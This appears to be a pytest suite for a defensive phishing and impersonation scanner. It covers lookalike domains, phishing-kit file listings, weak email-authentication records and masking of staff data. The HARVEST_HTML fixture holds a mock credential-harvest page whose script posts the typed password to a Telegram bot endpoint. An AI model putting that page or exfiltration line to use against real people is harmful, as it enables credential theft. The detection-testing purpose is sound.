"""Round 6 OSINT/social-engineering defense lane tests.

Defensive only: provided artifacts, offline, observed tier, PII masked.
Synthetic fixtures use example.invalid / corp.example style domains.
"""
from __future__ import annotations

import json

from app.models import ReconReport, RipReport, RipperSettings, Severity


def kinds(findings):
    return {f.metadata.get("kind") for f in findings}


def blob(result):
    return json.dumps(result.to_dict(), default=str)


# --------------------------------------------------------------- lookalikes
def test_lookalike_homoglyph_punycode_and_unicode():
    from app.osint_defense import score_lookalike

    # xn--80ak6aa92e is a punycode label decoding to a Cyrillic homoglyph
    # spelling of "apple"-style text; here build one for corp.example brand.
    owned = "corp.example"
    cyr = "c\u043erp.example"  # Cyrillic o
    hit = score_lookalike(owned, cyr)
    assert hit["score"] >= 80
    assert any("homoglyph" in r for r in hit["reasons"])
    puny = cyr.encode("idna").decode()
    assert puny.startswith("xn--")
    hit2 = score_lookalike(owned, puny)
    assert hit2["score"] >= 80
    assert any("punycode" in r for r in hit2["reasons"])
    assert hit2["decoded"] == cyr


def test_lookalike_typosquat_keyboard_missing_extra_tld_brand_keyword():
    from app.osint_defense import analyze_lookalikes, score_lookalike

    cases = {
        "corpp.example": "extra",          # doubled/extra char
        "cop.example": "missing",          # missing char
        "corp.exampel": "transpos",        # transposition in label... see below
        "corp-login.example": "keyword",
        "corpsecure.example": "keyword",
        "corp.example.net": "subdomain",   # owned name as subdomain trick
        "corp.invalid": "tld",
        "xorp.example": "keyboard",        # x adjacent to c on QWERTY
        "crp.example": "missing",
    }
    for cand, needle in cases.items():
        hit = score_lookalike("corp.example", cand)
        assert hit["score"] >= 40, (cand, hit)
        assert any(needle in r for r in hit["reasons"]), (cand, hit)

    findings, scored = analyze_lookalikes(
        ["corp.example"],
        ["corp.example", "login.corp.example", "unrelated.invalid",
         "corp-login.example", "corp.invalid"])
    cands = {s["candidate"] for s in scored}
    # exact owned + own subdomain are not lookalikes; unrelated is clean
    assert "corp.example" not in cands
    assert "login.corp.example" not in cands
    assert "unrelated.invalid" not in cands
    assert {"corp-login.example", "corp.invalid"} <= cands
    assert "domain-lookalike" in kinds(findings)
    assert all(f.tier == "observed" and f.confidence != "VERIFIED"
               for f in findings)
    assert scored == sorted(scored, key=lambda s: -s["score"])


def test_lookalike_negative_controls():
    from app.osint_defense import score_lookalike

    assert score_lookalike("corp.example", "corp.example")["score"] == 0
    assert score_lookalike("corp.example", "mail.corp.example")["score"] == 0
    assert score_lookalike("corp.example", "totally-different.invalid")["score"] < 40
    assert score_lookalike("", "corp.example")["score"] == 0
    assert score_lookalike("corp.example", "")["score"] == 0
    # rn -> m visual skeleton
    hit = score_lookalike("modern.example", "rnodern.example")
    assert hit["score"] >= 60 and any("skeleton" in r or "homoglyph" in r
                                      for r in hit["reasons"])


# ------------------------------------------------------------ phishing kits
KIT_LISTING = [
    "public_html/index.html",
    "public_html/login.php",
    "public_html/16shop/config.php",
    "public_html/antibot.php",
    "public_html/results.txt",
    "public_html/telegram.php",
    "public_html/microsoft-login/verify.php",
    "public_html/assets/logo.png",
]

LEGIT_LISTING = [
    "public_html/index.html",
    "public_html/login.php",
    "public_html/css/site.css",
    "public_html/images/logo.png",
    "public_html/about.html",
]


def test_phishing_kit_listing_indicators_and_cluster():
    from app.osint_defense import analyze_file_listing

    findings = analyze_file_listing(KIT_LISTING, owned_domains=["corp.example"])
    ks = kinds(findings)
    assert "phishing-kit-fingerprint" in ks
    assert "credential-dump-file" in ks
    assert "phishing-kit-cluster" in ks
    cluster = [f for f in findings
               if f.metadata["kind"] == "phishing-kit-cluster"][0]
    assert cluster.severity in (Severity.HIGH, Severity.CRITICAL)
    assert all(f.tier == "observed" and f.confidence != "VERIFIED"
               for f in findings)


def test_phishing_kit_listing_negative_control():
    from app.osint_defense import analyze_file_listing

    assert analyze_file_listing(LEGIT_LISTING,
                                owned_domains=["corp.example"]) == []


HARVEST_HTML = """<html><head><title>Sign in</title></head><body>
<img src="https://corp.example/assets/logo.png">
<form action="https://collect.example.invalid/post.php" method="post">
<input name="user"><input type="password" name="pass">
<input name="otp"><button>Sign in</button></form>
<script>fetch('https://api.telegram.org/bot123456:SECRETTOKENVALUE/sendMessage',
{method:'POST',body:document.querySelector('input[type=password]').value});
eval(atob('aGVsbG8='));</script></body></html>"""

LEGIT_HTML = """<html><body>
<img src="/assets/logo.png">
<form action="/login" method="post">
<input name="user" autocomplete="username">
<input type="password" name="pass" autocomplete="current-password">
</form><script>const x = atob('aGVsbG8='); console.log(x);</script>
</body></html>"""


def test_harvest_form_external_telegram_brand_hotlink_obfuscation():
    from app.osint_defense import analyze_page_html

    findings = analyze_page_html(
        HARVEST_HTML, name="login.html", page_host="login-corp.example.invalid",
        owned_domains=["corp.example"])
    ks = kinds(findings)
    assert "credential-form-external-post" in ks
    assert "credential-exfil-endpoint" in ks       # telegram bot endpoint
    assert "brand-asset-hotlink-password-form" in ks
    assert "obfuscated-exfil-js" in ks
    text = json.dumps([{"t": f.title, "d": f.description, "e": f.evidence,
                        "m": f.metadata} for f in findings], default=str)
    assert "SECRETTOKENVALUE" not in text
    assert all(f.confidence != "VERIFIED" and f.tier == "observed"
               for f in findings)


def test_legit_login_page_negative_control():
    from app.osint_defense import analyze_page_html

    findings = analyze_page_html(
        LEGIT_HTML, name="login.html", page_host="corp.example",
        owned_domains=["corp.example"])
    assert findings == []
    # password form posting to owned domain from owned page: clean
    html = ('<form action="https://auth.corp.example/login" method="post">'
            '<input type="password" name="p"></form>')
    assert analyze_page_html(html, page_host="corp.example",
                             owned_domains=["corp.example"]) == []


def test_password_form_get_and_card_fields():
    from app.osint_defense import analyze_page_html

    html = ('<form action="https://collect.example.invalid/x" method="get">'
            '<input type="password" name="p">'
            '<input name="cc-number" autocomplete="cc-number"></form>')
    ks = kinds(analyze_page_html(html, owned_domains=["corp.example"]))
    assert "credential-form-get" in ks
    assert "credential-form-external-post" in ks


# --------------------------------------------------------------- email auth
def _records(*rows):
    return [{"name": n, "type": t, "value": v} for n, v, t in
            [(r[0], r[2], r[1]) for r in rows]]


WEAK_DNS = {
    "domain": "corp.example",
    "inventory_complete": True,
    "records": [
        {"name": "corp.example", "type": "MX", "value": "10 mail.corp.example"},
        {"name": "corp.example", "type": "TXT",
         "value": "v=spf1 include:_spf.corp.example +all"},
        {"name": "_dmarc.corp.example", "type": "TXT",
         "value": "v=DMARC1; p=none; pct=25; sp=none; adkim=r; aspf=r"},
        {"name": "sel1._domainkey.corp.example", "type": "TXT",
         "value": "v=DKIM1; k=rsa; t=y; h=sha1; p=QUJD"},
    ],
}

STRONG_DNS = {
    "domain": "corp.example",
    "inventory_complete": True,
    "records": [
        {"name": "corp.example", "type": "MX", "value": "10 mail.corp.example"},
        {"name": "corp.example", "type": "TXT",
         "value": "v=spf1 mx -all"},
        {"name": "_dmarc.corp.example", "type": "TXT",
         "value": ("v=DMARC1; p=reject; sp=reject; pct=100; adkim=s; "
                   "aspf=s; rua=mailto:dmarc-reports@corp.example")},
        {"name": "sel1._domainkey.corp.example", "type": "TXT",
         "value": "v=DKIM1; k=ed25519; p=QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo="},
        {"name": "default._bimi.corp.example", "type": "TXT",
         "value": ("v=BIMI1; l=https://corp.example/logo.svg; "
                   "a=https://corp.example/vmc.pem")},
        {"name": "_mta-sts.corp.example", "type": "TXT",
         "value": "v=STSv1; id=20260101000000"},
        {"name": "_smtp._tls.corp.example", "type": "TXT",
         "value": "v=TLSRPTv1; rua=mailto:tls-reports@corp.example"},
    ],
    "mta_sts_policy": "version: STSv1\nmode: enforce\nmx: mail.corp.example\nmax_age: 604800\n",
}


def test_email_auth_weak_posture_depth():
    from app.osint_defense import analyze_email_auth

    findings, posture = analyze_email_auth(WEAK_DNS)
    ks = kinds(findings)
    assert "spf-plus-all" in ks
    assert "dmarc-p-none" in ks
    assert "dmarc-pct-partial" in ks
    assert "dmarc-missing-rua" in ks
    assert "dmarc-relaxed-alignment" in ks
    assert "dkim-weak-key" in ks
    assert "dkim-testing-mode" in ks
    assert "dkim-weak-hash" in ks
    assert "bimi-missing" in ks
    assert "mta-sts-missing" in ks
    assert "tls-rpt-missing" in ks
    p = posture["corp.example"]
    assert p["spf_present"] and p["dmarc_policy"] == "none"
    assert p["bimi_present"] is False and p["mta_sts_present"] is False
    assert all(f.confidence != "VERIFIED" for f in findings)


def test_email_auth_strong_posture_negative_control():
    from app.osint_defense import analyze_email_auth

    findings, posture = analyze_email_auth(STRONG_DNS)
    assert findings == [], [(f.metadata.get("kind"), f.title) for f in findings]
    p = posture["corp.example"]
    assert all(p[k] for k in ("spf_present", "dmarc_present", "dkim_present",
                              "bimi_present", "mta_sts_present",
                              "tls_rpt_present"))
    # rua local part masked in posture/evidence surfaces
    assert "dmarc-reports" not in json.dumps(posture)


def test_spf_lookup_chain_from_provided_records_and_cycles():
    from app.osint_defense import analyze_email_auth

    records = [{"name": "corp.example", "type": "TXT",
                "value": "v=spf1 include:a.example.invalid -all"}]
    # chain a -> b -> ... each adds lookups; total > 10
    names = [chr(ord("a") + i) for i in range(12)]
    for i, n in enumerate(names):
        nxt = f" include:{names[i + 1]}.example.invalid" if i + 1 < len(names) else ""
        records.append({"name": f"{n}.example.invalid", "type": "TXT",
                        "value": f"v=spf1 a mx{nxt} -all"})
    findings, posture = analyze_email_auth(
        {"domain": "corp.example", "records": records})
    assert "spf-too-many-lookups" in kinds(findings)
    assert posture["corp.example"]["spf_lookups"] > 10

    cyclic = {"domain": "corp.example", "records": [
        {"name": "corp.example", "type": "TXT",
         "value": "v=spf1 include:loop.example.invalid -all"},
        {"name": "loop.example.invalid", "type": "TXT",
         "value": "v=spf1 include:corp.example -all"}]}
    findings2, _ = analyze_email_auth(cyclic)  # must terminate
    assert "spf-include-cycle" in kinds(findings2)


def test_spf_mechanism_variants_and_dmarc_subdomain_policy():
    from app.osint_defense import analyze_email_auth

    for spf, kind in [
            ("v=spf1 ?all", "spf-neutral-all"),
            ("v=spf1 ~all", "spf-softfail-all"),
            ("v=spf1 ip4:0.0.0.0/0 -all", "spf-overbroad-network"),
            ("v=spf1 ptr -all", "spf-ptr-mechanism"),
            ("v=spf1 include:x.example.invalid", "spf-missing-all"),
            ("v=spf1 bogusmechanism -all", "spf-unknown-mechanism")]:
        findings, _ = analyze_email_auth({"domain": "corp.example", "records": [
            {"name": "corp.example", "type": "TXT", "value": spf}]})
        assert kind in kinds(findings), (spf, kinds(findings))

    findings, _ = analyze_email_auth({"domain": "corp.example", "records": [
        {"name": "_dmarc.corp.example", "type": "TXT",
         "value": "v=DMARC1; p=reject; sp=none; rua=mailto:r@corp.example"}]})
    assert "dmarc-weak-subdomain-policy" in kinds(findings)

    # partial data: a lone SPF record must not invent missing-everything claims
    findings, _ = analyze_email_auth({"domain": "corp.example", "records": [
        {"name": "corp.example", "type": "TXT", "value": "v=spf1 mx -all"}]})
    assert findings == []


def test_dkim_revoked_and_bimi_mta_sts_tls_rpt_detail():
    from app.osint_defense import analyze_email_auth

    findings, _ = analyze_email_auth({"domain": "corp.example", "records": [
        {"name": "old._domainkey.corp.example", "type": "TXT",
         "value": "v=DKIM1; k=rsa; p="},
        {"name": "default._bimi.corp.example", "type": "TXT",
         "value": "v=BIMI1; l=http://corp.example/logo.svg"},
        {"name": "_mta-sts.corp.example", "type": "TXT", "value": "v=STSv1"},
        {"name": "_smtp._tls.corp.example", "type": "TXT",
         "value": "v=TLSRPTv1"}],
        "mta_sts_policy": {"mode": "testing", "max_age": 3600}})
    ks = kinds(findings)
    assert "dkim-revoked-key" in ks
    assert "bimi-insecure-logo" in ks
    assert "mta-sts-missing-id" in ks
    assert "mta-sts-not-enforcing" in ks
    assert "tls-rpt-missing-rua" in ks


# ----------------------------------------------------------------- exposure
EXPOSURE_TEXT = """Team directory (internal)
Alice Smith — Chief Executive Officer
Bob Jones, Finance Director
Carol White — IT Administrator
Dave Brown — Help Desk Manager
Contact: alice.smith@corp.example, bob.jones@corp.example,
carol.white@corp.example, dave.brown@corp.example, support@corp.example
Internal wiki at wiki.corp.internal and vpn-gw01.corp.local,
file server fs01.corp.internal (10.4.5.6). Project Falcon codename "Falcon".
Codename: Bluefin. Author: Alice Smith. Last-Modified-By: Bob Jones.
Reports to: Carol White.
"""


def test_exposure_aggregate_masked_no_pii():
    from app.osint_defense import analyze_exposure

    findings, summary = analyze_exposure([EXPOSURE_TEXT])
    ks = kinds(findings)
    assert "email-pattern-exposure" in ks
    assert "employee-role-exposure" in ks
    assert "internal-hostname-exposure" in ks
    assert "project-codename-exposure" in ks
    assert "document-metadata-exposure" in ks
    assert summary["emails"]["distinct"] == 5
    assert summary["emails"]["pattern"] == "word.word"
    assert summary["employees"]["count"] >= 4
    text = json.dumps({"f": [{"t": f.title, "d": f.description,
                              "e": f.evidence, "m": f.metadata}
                             for f in findings], "s": summary}, default=str)
    for pii in ("Alice Smith", "alice.smith", "Bob Jones", "bob.jones",
                "Carol White", "Dave Brown", "Falcon", "Bluefin",
                "wiki.corp.internal", "vpn-gw01"):
        assert pii not in text, pii


def test_exposure_negative_controls():
    from app.osint_defense import analyze_exposure

    findings, summary = analyze_exposure([
        "Contact support@corp.example or sales@corp.example for help. "
        "Our manager and engineers are happy to help. See https://corp.example/about"])
    assert findings == []
    assert summary["employees"]["count"] == 0


# ------------------------------------------------------------- orchestration
def test_analyze_bundle_end_to_end_bounded_and_masked():
    from app.osint_defense import analyze_osint_defense

    result = analyze_osint_defense({
        "owned_domains": ["corp.example"],
        "candidate_domains": ["corp-login.example", "unrelated.invalid"] * 50,
        "files": KIT_LISTING,
        "pages": [{"name": "login.html", "host": "login-corp.example.invalid",
                   "html": HARVEST_HTML}],
        "dns": WEAK_DNS,
        "texts": [EXPOSURE_TEXT],
    })
    ks = kinds(result.findings)
    assert {"domain-lookalike", "phishing-kit-cluster", "spf-plus-all",
            "email-pattern-exposure"} <= ks
    assert result.summary["tier"] == "observed"
    assert result.summary["lookalikes"] >= 1
    assert all(f.tier == "observed" and f.confidence != "VERIFIED"
               for f in result.findings)
    text = blob(result)
    for secret in ("SECRETTOKENVALUE", "alice.smith", "Alice Smith"):
        assert secret not in text
    sr = result.to_scan_result()
    assert sr.scanner_name == "osint_defense"
    assert sr.metadata["summary"] == result.summary


def test_analyze_paths_json_html_listing_and_errors(tmp_path):
    from app.osint_defense import analyze_osint_defense_paths

    bundle = tmp_path / "bundle.json"
    bundle.write_text(json.dumps({
        "owned_domains": ["corp.example"],
        "candidate_domains": ["corpsecure.example"],
        "dns": WEAK_DNS,
        "texts": [EXPOSURE_TEXT]}), encoding="utf-8")
    webroot = tmp_path / "webroot"
    (webroot / "16shop").mkdir(parents=True)
    (webroot / "16shop" / "config.php").write_text("<?php ?>", encoding="utf-8")
    (webroot / "results.txt").write_text("x", encoding="utf-8")
    (webroot / "login.html").write_text(HARVEST_HTML, encoding="utf-8")

    result = analyze_osint_defense_paths(
        [str(bundle), str(webroot), str(tmp_path / "missing.txt")])
    ks = kinds(result.findings)
    assert "domain-lookalike" in ks
    assert "phishing-kit-fingerprint" in ks
    assert "credential-exfil-endpoint" in ks
    assert result.errors  # missing path recorded, not raised
    assert "SECRETTOKENVALUE" not in blob(result)


def test_zone_file_and_candidate_list_files(tmp_path):
    from app.osint_defense import analyze_osint_defense_paths

    zone = tmp_path / "dns-records.txt"
    zone.write_text(
        'corp.example. IN TXT "v=spf1 +all"\n'
        '_dmarc.corp.example. IN TXT "v=DMARC1; p=none"\n',
        encoding="utf-8")
    cands = tmp_path / "candidate-domains.txt"
    cands.write_text("corp-login.example\nunrelated.invalid\n", encoding="utf-8")
    result = analyze_osint_defense_paths(
        [str(zone), str(cands)], owned_domains=["corp.example"])
    ks = kinds(result.findings)
    assert "spf-plus-all" in ks and "dmarc-p-none" in ks
    assert "domain-lookalike" in ks


def test_bounded_inputs():
    from app.osint_defense import analyze_osint_defense

    result = analyze_osint_defense({
        "owned_domains": ["corp.example"],
        "candidate_domains": [f"corp{i}.example" for i in range(20000)],
        "texts": ["alice.smith@corp.example " * 50000],
        "files": [f"dir{i}/results.txt" for i in range(20000)],
    })
    assert len(result.findings) <= 1000
    assert result.summary["candidates_examined"] <= 5000


# ------------------------------------------------------------------- wiring
def test_models_and_report_wiring():
    settings = RipperSettings(
        osint_defense_paths=["a.json"], osint_owned_domains=["corp.example"])
    d = settings.to_dict()
    assert d["osint_defense_paths"] == ["a.json"]
    assert d["osint_owned_domains"] == ["corp.example"]
    report = ReconReport(url="", rip_report=RipReport(url=""))
    report.osint_defense = {"summary": {"findings": 1}}
    assert report.to_dict()["osint_defense"]["summary"]["findings"] == 1
    from app.report import generate_json_report
    assert json.loads(generate_json_report(report))["osint_defense"]


def test_cli_standalone_and_validation(tmp_path, capsys):
    from app.cli import build_parser, run_cli as main

    parser = build_parser()
    opts = parser.parse_args(
        ["--osint-defense", "a.json", "--osint-defense", "b/",
         "--owned-domain", "corp.example", "--owned-domain", "corp.invalid"])
    assert opts.osint_defense_paths == ["a.json", "b/"]
    assert opts.osint_owned_domains == ["corp.example", "corp.invalid"]

    bundle = tmp_path / "bundle.json"
    bundle.write_text(json.dumps({
        "candidate_domains": ["corp-login.example"],
        "dns": WEAK_DNS}), encoding="utf-8")
    out = tmp_path / "out.json"
    rc = main(["--osint-defense", str(bundle),
               "--owned-domain", "corp.example",
               "--json", str(out), "--quiet"])
    assert rc == 2  # high-severity lookalike / spf +all present
    data = json.loads(out.read_text(encoding="utf-8"))
    assert data["osint_defense"]["summary"]["findings"] >= 1
    assert any(s["scanner_name"] == "osint_defense" for s in data["scans"])

    rc = main(["--osint-defense", str(tmp_path / "nope.json")])
    assert rc == 1
    rc = main(["--osint-defense", str(bundle),
               "--owned-domain", "not a domain!!"])
    assert rc == 1


def test_worker_dispatch_and_aliases():
    from app.osint_defense import OsintDefenseScanner
    from app.worker import RipperWorker as ReconWorker

    settings = RipperSettings(osint_defense_paths=[],
                              osint_owned_domains=["corp.example"])
    scanner = OsintDefenseScanner(RipReport(url=""), settings)
    assert scanner.name == "osint_defense"
    result = scanner.scan()
    assert result.metadata.get("enabled") is False

    # alias accepted by CLI scanner validation
    from app.cli import _VALID_SCANNERS
    assert {"osint_defense", "osint-defense", "phishing-defense",
            "impersonation"} <= set(_VALID_SCANNERS)
    assert ReconWorker is not None
